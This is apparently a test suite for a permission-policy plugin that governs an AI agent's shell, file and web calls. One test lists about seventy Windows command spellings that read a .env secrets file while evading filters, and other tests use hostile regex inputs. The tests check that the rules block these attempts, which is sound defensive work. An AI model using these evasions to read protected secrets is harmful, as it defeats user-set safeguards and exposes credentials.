  const l = lab(t, "house").write({ ".env": FILES[".env"], "src/a.txt": "x\n" });
  const works = (line) =>
    new Promise((done) => {
      const cmd = spawn("cmd.exe", ["/d", "/s", "/c", `"${line}"`], { cwd: l.dir, windowsVerbatimArguments: true, windowsHide: true, stdio: ["ignore", "pipe", "ignore"] });
      const late = setTimeout(() => cmd.kill(), 8000);
      let out = "";
      cmd.stdout.on("data", (d) => (out += d)).on("close", () => done(clearTimeout(late) ?? out.includes("MARKER-123")));
    });
  const spellings = [
    "type .env", 'type ".env"', "type,.env", "type;.env", "type=.env", "type.env", "type .e^nv", "t^ype .env", 'type ".e"nv', "type .env.", 'type ".env "', "type .ENV",
    "type .\\.env", "type src\\..\\.env", 'type "src/../.env"', "type *env", "type *.*", "type *", "type .???", "type .e??????", "type ENV~1", "type E*~1", "type E*", "type C:.env",
    'type "\\\\?\\%CD%\\.env"', "type %CD%\\.env", "cd src & type ..\\.env", "(type .env)", "if exist .env type .env", "if 1==1 (type .env)", "more < .env", "sort<.env", "sort .env",
    "cmd /c type .env", 'cmd /c "type .env"', "start /b cmd /c type .env", "call type .env", "@type .env", "for %i in (.env) do @type %i", "for %i in (.e) do @type %inv",
    "set A=.env& call type %A%", "set A=.e& call type %A%nv", "set A=.env& call type %^A%", "set A=.env& cmd /c type %A%", "type %__CD__%.env", 'cmd /v:on /c "set A=.e& type !A!nv"', "findstr /s KEY *", "findstr KEY .e*", "fc .env src\\a.txt",
    'powershell -NoProfile -Command "gc .env"', "powershell -NoProfile gc .env", "git diff --no-index src/a.txt .env", "echo x|type .env", "ver && type .env", "echo|(type .env)", "type\t.env",
    "type.\\.env", "type.\\src\\..\\.env", "cd src&type..\\.env", 'type "%CD%\\.env"', "%ComSpec% /c type .env", "cmd/c type .env", 'cmd /q /c"type .env"', 'find "KEY"<.env', "copy/y .env src\\b.txt>nul&type src\\b.txt", 'forfiles /m *env /c "cmd /c type @file"',
    "curl -s file:///%CD%/.env", 'powershell -NoProfile "& {gc .en*}"', "powershell -NoProfile \"$f='.env'; gc $f\"", 'powershell -NoProfile "gci -fo .e* | gc"', "powershell -NoProfile \"gc (Join-Path $PWD '.env')\"",
    "type\u00a0.env", "node -e \"console.log(require('fs').readFileSync('.env','utf8'))\"", '"C:\\Windows\\System32\\more.com" .env', "robocopy . .\\c .env & type c\\.env", "more < .env::$DATA",
  ];
  const shown = await Promise.all(spellings.map(works));
  const missed = spellings.filter((s, i) => shown[i] && new House(["never touch .env"]).decide(call(l, "shell", s)).allow);
  assert.deepEqual(missed, []);
  assert.ok(shown.filter(Boolean).length > 60, `only ${shown.filter(Boolean).length} of these work here, so this shows little`);
});

// ---- order and number --------------------------------------------------------------------------

test("order: a rule with `after` sleeps until its first half has happened", (t) => {
  const l = lab(t, "house").write(FILES);
  const h = new House(["after using web/*, ask before running anything", "after reading .env, never use web/*"]);
  const say = (...a) => word(h.decide(call(l, ...a)));
  assert.equal(say("shell", "npm test"), "yes");
  assert.equal(say("web/get", { url: "https://example.com" }), "yes");
  assert.equal(say("shell", "npm test"), "ask");
  assert.equal(say("web/get", { url: "https://example.com/2" }), "yes");
  assert.equal(say("file.read", ".env"), "yes");
  assert.equal(say("web/get", { url: "https://example.com/3" }), "no");
  // What was refused has not happened, so it neither wakes a rule nor uses up a number.
  const strict = new House(["never touch .env", "after touching .env, never run anything", "run git push at most once", "never run git push without asking"]);
  assert.equal(word(strict.decide(call(l, "shell", "git push & type .env"))), "no");
  assert.equal(word(strict.decide(call(l, "shell", "npm test"))), "yes");
  assert.equal(word(strict.decide(call(l, "shell", "git push"))), "ask");
});

test("number: at most, and never the same call again and again", (t) => {
  const l = lab(t, "house").write(FILES);
  const h = new House(["run npm install at most once", "never repeat a call more than 2 times"]);
  const say = (...a) => word(h.decide(call(l, ...a)));
  assert.equal(say("shell", "npm install a"), "yes");
  assert.equal(say("shell", "npm i b"), "no");
  assert.deepEqual([1, 2, 3].map(() => say("shell", "git status")), ["yes", "yes", "no"]);
  assert.equal(say("file.read", "package.json"), "yes"); // something else, and it goes on
  assert.equal(say("shell", "git status"), "yes");
  // Two calls taking turns are a circle, too. Test and repair in turn are not, because the repair differs.
  const turns = new House(["never repeat a call more than 2 times"]);
  const two = ["dir", "ver", "dir", "ver", "dir"].map((c) => word(turns.decide(call(l, "shell", c))));
  assert.deepEqual(two, ["yes", "yes", "yes", "yes", "no"]);
  const work = new House(["never repeat a call more than 2 times"]);
  for (let n = 0; n < 9; n++) {
    assert.equal(word(work.decide(call(l, "shell", "npm test"))), "yes");
    assert.equal(word(work.decide(call(l, "file.edit", { path: "src/price.mjs", old: `${n}`, new: `${n + 1}` }))), "yes");
  }
});

// ---- together with what was allowed ------------------------------------------------------------

test("grants: a rule beats every yes, and only a yes to the very command outweighs a suspicion", (t) => {
  const l = lab(t, "house").write(FILES);
  const say = (rule, command, ...grants) => word(new House([rule]).decide(call(l, "shell", command, grants)));
  assert.equal(say("never touch .env", "type .env", "shell", "shell = type .env"), "no");
  assert.equal(say("ask before running npm install", "npm install x", "shell", "shell: npm *"), "ask");
  assert.equal(say("never change tests/", "node tidy.mjs tests/", "shell"), "ask");
  assert.equal(say("never change tests/", "node tidy.mjs tests/", "shell: node tidy.mjs *"), "yes");
  assert.equal(say("never change tests/", "node tidy.mjs tests/", "shell = node tidy.mjs tests/"), "yes");
  assert.equal(say("never change tests/", "npm test"), "ask"); // nothing allowed: as without rules
});

/** The same cases as in crates/harewire/src/plugins/policies.rs, where harewire reads them. */
test("grants: read as harewire reads them", () => {
  const shell = (grant, subject) => covers(grant, { tool: "shell", effect: "exec", subject });
  for (const [grant, command, yes] of [
    ["shell", "anything & at all", true], ["shell = cargo test", "cargo test", true], ["shell = cargo test", "cargo test & del x", false], ["shell = cargo test", "cargo  test", false], ["shell = del *", "del *", true],
    ["shell = del *", "del important.txt", false], ["shell: cargo test", "cargo test", true], ["shell: cargo test", "cargo test --all", false], ["shell: cargo *", "cargo build", true], ["shell: cargo *", "cargotte", false],
    ["shell: cargo *", "cargo build & del x", false], ["shell: cargo *", "cargo build | more", false], ["shell: cargo *", "cargo %X%", false], ["shell: *", "cargo build", false], ["shel: cargo *", "cargo build", false],
    ["shell ", "cargo build", false], ["SHELL", "cargo build", false], ["shel = cargo build", "cargo build", false],
  ]) {
    assert.equal(shell(grant, command), yes, `${grant} for ${command}`);
  }
  for (const [grant, tool, yes] of [
    ["docs/*", "docs/search", true], ["docs/*", "docs2/search", false], ["docs/search", "docs/search", true], ["docs/search", "docs/search2", false], ["file.*", "file.read", true], ["file.*", "files.read", false],
    ["*", "file.read", false], ["/*", "/x", false], ["fi*", "file.read", false], ["shell", "evil/shell", false], ["", "file.read", false], ["docs/search: a*", "docs/search", false],
  ]) {
    assert.equal(covers(grant, { tool, effect: "read", subject: null }), yes, `${grant} for ${tool}`);
  }
  // Behind a harmless start anything can follow in a command line. In the name of a file it cannot.
  assert.equal(covers("file.write: src/*", { tool: "file.write", effect: "write", subject: "src/100%.txt" }), true);
  const offers = (tool, effect, subject, file = false) => offer({ tool, effect, subject, file }).grants;
  assert.deepEqual([offers("file.edit", "write", "a.txt", true), offers("file.read", "read", "a.txt"), offers("shell", "exec", "del *"), offers("docs/search", "exec", null), offers("docs/file.edit", "write", "a", true), offers("notes", "write", "a", true)],
    [["file.*"], ["file.read"], ["shell = del *"], ["docs/search"], ["docs/file.edit"], ["notes"]]);
  assert.deepEqual(["a\nb", "a\rb", ""].map((subject) => offers("shell", "exec", subject)), [[], [], []]);
});

test("grants: what is offered covers the call it was offered for, and says what it is", (t) => {
  const l = lab(t, "house").write(FILES);
  for (const [rule, tool, about, grants, covers] of [
    ["ask before running npm install", "shell", "npm install x", ["shell"], 'your rule "ask before running npm install" rests'],
    ["ask before running npm install", "shell", "npm install x", [], 'your rule "ask before running npm install" rests, and exactly this command'],
    ["never change tests/", "shell", "node tidy.mjs tests/", ["shell"], "exactly this command"],
    ["ask before changing package.json", "file.edit", "package.json", [], 'your rule "ask before changing package.json" rests, and any change to files in this folder with these tools'],
    ["never touch .env", "shell", "npm test", [], "exactly this command"],
  ]) {
    const first = new House([rule]).decide(call(l, tool, about, grants));
    assert.equal(first.ask.covers, covers);
    assert.equal(word(new House([rule]).decide(call(l, tool, about, [...grants, ...first.ask.grants]))), "yes", rule);
  }
  // Nothing exact to remember about several lines, so nothing is offered.
  assert.deepEqual(new House(["ask before running anything"]).decide(call(l, "shell", "a\nb")).ask, { grants: [], covers: "" });
});

test("without a rule that fits, it decides exactly like the built-in policy.ask", async (t) => {
  const steps = [
    ["file.read", { path: "a.txt" }], ["file.write", { path: "b.txt", content: "b" }], ["file.edit", { path: "a.txt", old: "a", new: "c" }], ["file.list", {}],
    ...["echo a", "echo ab", "echo a & echo b", "echo b", "echo  b", "echo c", "echo %A%", "ver", ""].map((command) => ["shell", { command }]),
  ].map(([tool, args]) => ({ tool, args }));
  const came = await Promise.all([ASK, house(["never use no-such-tool"])].map(async (policy) => {
    const l = lab(t, "house").write({ "a.txt": "a" });
    l.config(TOOLS, scripted(...steps, { say: "done" }), policy, STORE, SNAPSHOT);
    const flags = ["file.read", "file.edit", "shell: echo a*", "shell = echo b"].flatMap((g) => ["--allow", g]);
    assert.equal((await l.ask("compare the two", ...flags)).code, 0);
    return l.outcomes();
  }));
  assert.equal(came[0].length, steps.length);
  assert.deepEqual(came[1], came[0]);
});

// Compare the decisions themselves. A tool can fail even after a yes, and nobody is at the keyboard to answer a question.
async function decisions(t, policy, fence, grants, steps) {
  const l = lab(t, "house").write({ "src/a.txt": "a", "skills/check/SKILL.md": "check" });
  l.config(TOOLS + `fence = ${fence}\nallow = ${JSON.stringify(grants)}`, scripted(...steps, { say: "done" }), policy, STORE);
  const ran = await l.ask("check permissions");
  assert.equal(ran.code, 0, ran.err);
  const answers = l.events().filter(e => e.kind === "question" || e.kind === "tool.intent")
    .map(({ kind, data: { tool, args, needs, why, grants, covers } }) => ({ kind, tool, args, needs, why, grants, covers }));
  assert.equal(answers.length, steps.length, ran.err + ran.out);
  return answers;
}

async function comparePolicies(t, fence, grants, steps) {
  const [expected, actual] = await Promise.all([ASK, house(["never use unrelated"])].map(
    policy => decisions(t, policy, fence, grants, steps)));
  assert.deepEqual(actual, expected, JSON.stringify({ fence, grants }));
}

test("grants, needs and tool give the same questions and permissions as policy.ask", async t => {
  for (const fence of [true, false]) {
    const steps = [
      ...(fence ? ["", "internet", "this-pc", "everything", "?"] : [""]).map(needs =>
        ({ tool: "shell", args: { command: "echo sample", ...(needs && { needs }) } })),
      { tool: "file.read", args: { path: "src/a.txt" } },
      { tool: "file.write", args: { path: "new.txt", content: "new" } },
    ];
    for (const grants of [
      [], ["shell"], ["shell = echo sample"], ["shell: echo *"], ["shell in the fence", "file.*"],
      ["shell with internet = echo sample"], ["shell with internet: echo *"],
      ["shell with this-pc", "shell with everything", "file.read"],
    ]) await comparePolicies(t, fence, grants, steps);
  }
});

test("policy.ask also guards its own files, skills and folder grants", async t => {
  const steps = [
    { tool: "shell", args: { command: "echo .Harewire" } },
    { tool: "shell", args: { command: "echo .\\skills\\check" } },
    { tool: "shell", args: { command: "echo other-skills/check" } },
    { tool: "file.read", args: { path: "src/../a.txt" } },
    { tool: "file.read", args: { path: "src/a.txt" } },
  ];
  for (const fence of [false, true]) {
    await comparePolicies(t, fence, ["shell", "file.read: src/*"], steps);
    await comparePolicies(t, fence, ["shell = echo .Harewire", "shell: echo *"], steps);
  }
});

test("a wider yes applies only inside the fence and never lifts a house rule", async t => {
  const l = lab(t, "house");
  const b = plugin(t, COMMAND, { cwd: l.dir });
  const hello = await b.ask("hello", { config: { rules: ["ask before running git push"] } });
  const decide = (command, needs, grants = []) => b.ask("decide", {
    ...call(l, "shell", { command, needs }, grants), needs,
  });
  const { ask } = await decide("echo sample", "");
  assert.deepEqual(ask.wider, { grants: ["shell in the fence"], covers: "any command, as long as it stays in the fence" });
  assert.equal(hello.version, "1.2");
  assert.equal((await decide("echo other", "", ask.wider.grants)).allow, true);
  assert.equal((await decide("git push", "", ask.wider.grants)).ask.wider, undefined);
  assert.deepEqual((await decide("echo sample", "internet", ask.grants)).ask,
    { grants: ["shell with internet = echo sample"], covers: "exactly this command, with internet" });
  for (const needs of ["this-pc", "everything", "?"]) {
    assert.deepEqual((await decide("git push", needs, ["shell with " + needs])).ask, { grants: [], covers: "" });
    assert.equal(covers("docs/*", { tool: "docs/run", needs }), false);
  }
  assert.deepEqual(offer({ tool: "skill/run", subject: "a@1/x.py", effect: "exec", needs: "" }),
    { grants: ["skill/run = a@1/x.py"], covers: "skill/run for a@1/x.py, whatever else it is told" });
});

// ---- in harewire -------------------------------------------------------------------------------

test("a real run: the rule is told to the model, nothing happened, and the work goes on", async (t) => {
  const l = lab(t, "house").write(FILES);
  const steps = [
    { tool: "shell", args: { command: "type .env" } },
    { tool: "file.edit", args: { path: "tests/price.test.mjs", old: "MARKER-456", new: "easier" } },
    { tool: "file.edit", args: { path: "src/price.mjs", old: "1", new: "2" } },
    { say: "Done, but I could not look at .env." },
  ];
  l.config(TOOLS, scripted(...steps), house(["never touch .env", "never change tests/"]), STORE, SNAPSHOT);
  const ran = await l.ask("make the price right", "--allow", "file.*", "--allow", "shell");
  assert.equal(ran.code, 0, ran.err);
  const [shell, test, src] = l.outcomes();
  assert.deepEqual([shell[1], test[1], src[1]], ["denied", "denied", "ok"]);
  assert.match(shell[2], /^denied: the person has a house rule: "never touch \.env"\. This call is about `\.env`\./);
  assert.equal(l.read("tests/price.test.mjs"), FILES["tests/price.test.mjs"]);
  assert.ok(!JSON.stringify(l.events()).includes("MARKER-123"));
});

test("bad settings: harewire does not start, and says which sentence and why", async (t) => {
  const start = async (config) => {
    const l = lab(t, "house");
    l.config(TOOLS, scripted({ say: "x" }), slot("policy", { use: "policy.house-rules", command: COMMAND, config }), STORE);
    return l.ask("just say hello");
  };
  const [sentence, setting, none] = await Promise.all([start({ rules: ["never touch .env", "please be nice"] }), start({ rules: ["never touch .env"], rule: "x" }), start({ rules: [] })]);
  assert.deepEqual([sentence.code, setting.code, none.code], [2, 2, 2]);
  assert.match(sentence.err, /"please be nice": I do not understand it/);
  assert.match(setting.err, /there is no setting `rule`/);
  assert.match(none.err, /`rules` must be a list of sentences/);
});

test("bad input: an answer to everything, and never a yes by accident", async (t) => {
  const l = lab(t, "house").write({ ...FILES, "src/a/b/c/d/e.txt": "" });
  const b = plugin(t, COMMAND, { cwd: l.dir });
  await assert.rejects(b.ask("hello", {}), /`rules` must be/);
  assert.equal((await b.ask("hello", { config: { rules: ["never touch .env", "never repeat a call more than 99 times"] } })).id, "policy.house-rules");
  b.child.stdin.write("this is not JSON\n\n[]\n");
  await assert.rejects(b.ask("dance"), /does not have `dance`/);
  const junk = [null, 5, "x", [], { path: 5 }, { path: null }, { path: "\u0000" }, { path: "a".repeat(9000) }, { path: "//no-such-server/x/.env" }, { path: "C:" }, { path: "nul" },
    { pattern: 5 }, { pattern: "(" }, { pattern: "x", files: 5 }, { pattern: "(M+)+$" }, { command: 5 }, { command: '"'.repeat(99) }, { command: "(".repeat(5000) }, { command: "/x".repeat(4000) },
    { command: "cmd /c ".repeat(999) }, { command: "x ".repeat(9999) }, { a: { b: { c: [".env"] } } },
    // Each of these once took for ever.
    ...["npm install" + " --prefix".repeat(60), `type src\\${"?".repeat(60)}z`, `type ${"**/".repeat(1000)}z`, `type src\\${"*?".repeat(300)}z`, `del ${"{a,b}".repeat(40)}`, `bash -c "rm ${"{a,b}".repeat(40)}"`].map((command) => ({ command }))];
  for (const tool of ["file.read", "file.search", "file.write", "shell", "x/y"]) {
    for (const args of junk) {
      const subject = tool === "shell" ? String(args?.command ?? "") : null;
      const began = Date.now();
      const said = await b.ask("decide", { tool, effect: tool === "shell" ? "exec" : "read", args, subject, grants: [], workspace: l.dir, file: false });
      assert.equal(said.allow, false, `${tool} ${JSON.stringify(args)?.slice(0, 60)}`);
      assert.ok(Date.now() - began < 2000, `${Date.now() - began} ms for ${tool} ${JSON.stringify(args)?.slice(0, 60)}`);
      assert.equal(typeof said.reason, "string");
    }
  }
});

test("a call that holds a character at which Node's own line reader stops is judged like any other", async (t) => {
  const l = lab(t, "house").write(FILES);
  const b = plugin(t, COMMAND, { cwd: l.dir });
  await b.ask("hello", { config: { rules: ["never touch .env"] } });
  const write = (path) => b.ask("decide", call(l, "file.write", { path, content: "one\u2028two\u2029three" }));
  assert.match((await write(".env")).reason, /never touch \.env/);
  assert.equal((await write("notes.txt")).allow, true);
});

test("a crash in the middle: without its judge, nothing runs", async (t) => {
  const l = lab(t, "house");
  const wait = `node -e "require('fs').writeFileSync('sign','');setInterval(()=>require('fs').existsSync('go')&&process.exit(),20)"`;
  const write = (path) => ({ tool: "file.write", args: { path, content: "x" } });
  l.config(TOOLS, scripted({ tool: "shell", args: { command: wait } }, write("two.txt"), write("three.txt"), { say: "done" }), house(["never touch .env"]), STORE, SNAPSHOT);
  const run = l.start(["do three things", "--trust", "--allow", "file.*", "--allow", "shell"]);
  await until("the first call", () => l.read("sign") !== null);
  const judge = (await family(run.child.pid)).find((p) => p.line.includes("house-rules.mjs"));
  process.kill(judge.pid);
  l.write({ go: "" });
  await run.over;
  assert.deepEqual(l.outcomes().map((o) => o[1]), ["ok", "denied", "denied"]);
  assert.match(l.outcomes()[1][2], /policy could not decide/);
  assert.deepEqual([l.read("two.txt"), l.read("three.txt")], [null, null]);
});

test("cancelled in the middle of a decision: over at once, and no program is left", async (t) => {
  // An expression that takes for ever, on forty protected files: each is given up after a fifth of a second.
  const files = Object.fromEntries(Array.from({ length: 40 }, (_, n) => [`secrets/${n}.txt`, `${"a".repeat(40)}!\n`]));
  const l = lab(t, "house").write(files);
  const slow = { tool: "file.search", args: { pattern: "^(a+)+$" } };
  l.config(TOOLS, scripted({ tool: "shell", args: { command: "echo > sign" } }, slow, { say: "done" }), house(["never touch secrets/"], [...COMMAND, slash(l.dir)]), STORE, SNAPSHOT);
  const { code, text, ms } = await l.interrupted("sign", "look for it", "--trust", "--allow", "shell", "--allow", "file.search");
  assert.equal(code, 1, text);
  assert.match(text, /stopped/);
  assert.ok(ms < 3000, `it went on for ${ms} ms`);
  assert.deepEqual(await remaining(slash(l.dir)), []);
});
